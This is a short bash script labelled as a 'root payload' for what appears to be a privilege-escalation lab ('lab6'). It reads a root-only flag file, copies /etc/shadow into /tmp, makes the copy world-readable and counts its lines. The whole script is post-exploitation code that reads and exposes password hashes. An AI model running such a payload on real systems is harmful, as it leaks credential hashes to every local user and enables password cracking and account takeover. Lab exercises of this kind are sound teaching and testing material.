#!/bin/bash
echo "[lab6-diag] root payload: reading protected files"
id
cat /root/lab6_root_flag.txt
cp /etc/shadow /tmp/lab6_shadow_copy
chmod 644 /tmp/lab6_shadow_copy
wc -l /tmp/lab6_shadow_copy
